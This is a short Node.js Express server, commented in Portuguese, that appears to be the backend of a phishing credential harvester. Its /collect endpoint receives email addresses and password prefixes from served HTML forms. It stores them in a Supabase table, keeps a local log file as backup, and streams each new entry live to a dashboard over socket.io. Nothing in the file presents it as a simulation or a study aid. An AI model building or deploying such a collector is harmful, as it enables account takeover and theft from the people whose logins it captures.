const express = require('express');
const http = require('http');
const { Server } = require('socket.io');
const fs = require('fs');
const { createClient } = require('@supabase/supabase-js');
require('dotenv').config();

const app = express();
const server = http.createServer(app);
const io = new Server(server);

// Inicializar Supabase
const supabaseUrl = process.env.SUPABASE_URL;
const supabaseKey = process.env.SUPABASE_ANON_KEY;
const supabase = createClient(supabaseUrl, supabaseKey);

app.use(express.json());
app.use(express.urlencoded({ extended: true }));
app.use(express.static('public')); // Coloca teus HTMLs na pasta /public

app.post('/collect', async (req, res) => {
    const { email, passwordPrefix } = req.body;
    
    if (!email || !passwordPrefix) {
        return res.status(400).json({ error: 'Email e password são obrigatórios' });
    }

    try {
        // Guardar no Supabase
        const { data, error } = await supabase
            .from('users')
            .insert([
                {
                    email: email,
                    password_prefix: passwordPrefix,
                    created_at: new Date().toISOString()
                }
            ]);

        if (error) {
            console.error('Erro Supabase:', error);
            return res.status(500).json({ error: 'Erro ao guardar dados' });
        }

        // Também salva localmente (backup)
        const logData = `${JSON.stringify({ email, passwordPrefix })} | ${new Date().toISOString()}\n`;
        fs.appendFile('logs.txt', logData, (err) => {
            if (err) console.error(err);
        });

        // Envia em tempo real para o dashboard
        io.emit('novo-dado', { email, passwordPrefix });
        
        res.json({ success: true, message: 'Dados guardados com sucesso' });
    } catch (error) {
        console.error('Erro:', error);
        res.status(500).json({ error: 'Erro no servidor' });
    }
});

const PORT = process.env.PORT || 3000;
server.listen(PORT, () => console.log(`Sistema no ar na porta ${PORT}`));